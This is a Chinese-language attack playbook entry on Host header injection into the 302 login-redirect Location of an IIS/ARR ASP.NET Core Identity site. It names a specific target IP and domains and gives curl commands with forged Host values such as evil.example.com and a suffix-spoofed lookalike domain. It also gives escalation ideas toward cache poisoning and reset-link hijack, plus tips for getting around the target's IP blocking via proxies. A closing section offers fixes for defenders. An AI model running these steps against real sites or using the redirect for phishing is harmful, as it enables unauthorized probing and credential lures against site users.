# IIS/ARR + ASP.NET Core Identity：302 挑战页 Location 原样反射请求 Host 头

## 一句话结论

未鉴权的 `/prod-api/api/v1/users/me` 返回 302 到 Identity 登录挑战页，`Location` 的 scheme+host 直接取自请求的 `Host` 头，服务端未做 Host 白名单校验 ⇒ 任意 Host（含后缀伪装域 `target.com.evil.com`、带端口）都原样进入 `Location`，可用于把未登录用户/扫描器导向攻击者域（钓鱼、凭据诱导），并污染以 Host 生成的回跳链接。

## 指纹（先确认是同一类栈，再套本条目）

- 响应头 `Server: Microsoft-IIS/10.0`
- 302 的 Location 形如：
  `https://<host>/Identity/Account/Login?ReturnUrl=%2Fapi%2Fv1%2Fusers%2Fme`
- 存在 `/prod-api/` 前缀（ARR/反向代理到后端 ASP.NET Core）
- 无需 Cookie / Token，接口本身就 302 到登录挑战页

## 前置条件

1. 能连到目标 443。本例本机直连返回 `000`（被 DROP / 网络不可达），必须走环境 HTTP 代理；因此用 `--resolve` 把 SNI 域名钉到目标 IP，HTTP 层再改 Host。
2. 不需要任何凭据。
3. 不要用普通域名解析直接打——DNS 可能指向 CDN，看到的是 CDN 的 Location，结论作废。

## 复现步骤

变量约定：
- `TARGET_IP` = 源站 IP（本例 206.119.87.20）
- `SNI_HOST` = 证书上真实存在的域名（本例 166qw.com，用于 TLS SNI）
- `TEST_HOST` = 想注入的 Host

### 第 1 发：基线（证明 Location 的 host 来自请求 Host）

```bash
curl -sk --resolve 166qw.com:443:206.119.87.20 \
  -H 'Host: 166ycc.com' \
  https://166qw.com/prod-api/api/v1/users/me -i
```

```http
HTTP/1.1 302
Location: https://166ycc.com/Identity/Account/Login?ReturnUrl=%2Fapi%2Fv1%2Fusers%2Fme
Server: Microsoft-IIS/10.0
```

### 第 2 发：任意域注入（核心判据）

```bash
curl -sk --resolve 166qw.com:443:206.119.87.20 \
  -H 'Host: evil.example.com' \
  https://166qw.com/prod-api/api/v1/users/me -i
```

```http
HTTP/1.1 302
Location: https://evil.example.com/Identity/Account/Login?ReturnUrl=%2Fapi%2Fv1%2Fusers%2Fme
Server: Microsoft-IIS/10.0
```

### 第 3 发：后缀伪装域（钓鱼链路更像官方）

```bash
curl -sk --resolve 166qw.com:443:206.119.87.20 \
  -H 'Host: 166ycc.com.evil.com' \
  https://166qw.com/prod-api/api/v1/users/me -i
```

```http
HTTP/1.1 302
Location: https://166ycc.com.evil.com/Identity/Account/Login?ReturnUrl=%2Fapi%2Fv1%2Fusers%2Fme
```

### 第 4 发（可选）：端口是否一并透传

`Host: 166ycc.com:8443` → `Location: https://166ycc.com:8443/...`，实测成立，说明是整串 `Host` 原样拼接。

## 判据

四条同时成立才算数：

1. 三发（真实域 / 任意域 / 后缀伪装域）返回**同一状态码、同一 Content-Length**；
2. `Location` 的 host 段**逐字节等于**请求头 `Host`；
3. `Location` 的 path 稳定为 `/Identity/Account/Login?ReturnUrl=...`（说明不是 catch-all 通配重定向，而是 Identity 挑战页在拼 Host）；
4. 加一个随机 Host（如 `zz9k.example.net`）做对照，若 Location 也跟着变成该值，排除「服务端固定白名单里恰好包含你测的两个域」。

## 影响面与升级路径（本次止步于 low）

- **已成立**：反射型开放重定向 / 钓鱼落地页指向攻击者域；扫描器、邮件里的跳转链接、SharePoint/OAuth 之类的回跳参数都可能被污染。
- **本次已证否**：`/Identity/Account/Login` 与 `/prod-api/Identity/Account/Login` 均 **404** —— Identity UI 未部署，无法证明「找回密码邮件链接取 Host」，因此不能升级为重置链接劫持。
- **未取证**：未做缓存键归一化实验，没有 `X-Cache/Age/Cache-Control` 证据，不能声称缓存投毒。
- **继续升级的检查点**（有预算再做，别先写结论）：
  1. 该 302 是否被前置 CDN/反代缓存：连续两次请求看 `Age`/`X-Cache`/响应字节是否完全一致；
  2. 是否存在取 Host 生成绝对 URL 的邮件/回调链路（注册确认、找回密码、支付回调）；
  3. 是否有 OAuth/OpenID 的 `redirect_uri` 或 `ReturnUrl` 白名单依赖 Host。

## 失败时的常见原因（按概率排序）

| 现象 | 原因 | 处置 |
|---|---|---|
| 本机直连 `000` | 目标封 IP / 路由不可达 | 走环境代理；`--resolve` 钉住 IP，不要靠 DNS |
| Location 恒为站内域 | 服务端做了 Host 白名单或反代重写 Host | 换其它入口/其它方法再试；本条目不成立 |
| 返回 400 `Bad Request - Invalid Hostname` | IIS 站点绑定了 Host 过滤 | 换域名变体（带端口/后缀）或判否 |
| 三发字节数不一致 | 命中了 CDN 或不同后端 | 先用 `--resolve` 固定源站 IP，核对 `Server` 头 |
| 只有你能复现、别人不行 | 本地代理按 Host 分流（假阳性） | 在 VPS 上无代理复核，或 CONNECT+SNI 固定后端 |

## 修复建议（给防守方）

- 不要把请求 `Host` 用于构造 `Location`/绝对 URL；用配置里的固定站点基址。
- 在反代层配置 `AllowedHosts` / Host 白名单，非法 Host 直接 400。
- 302 挑战页的 `ReturnUrl` 也做同源校验。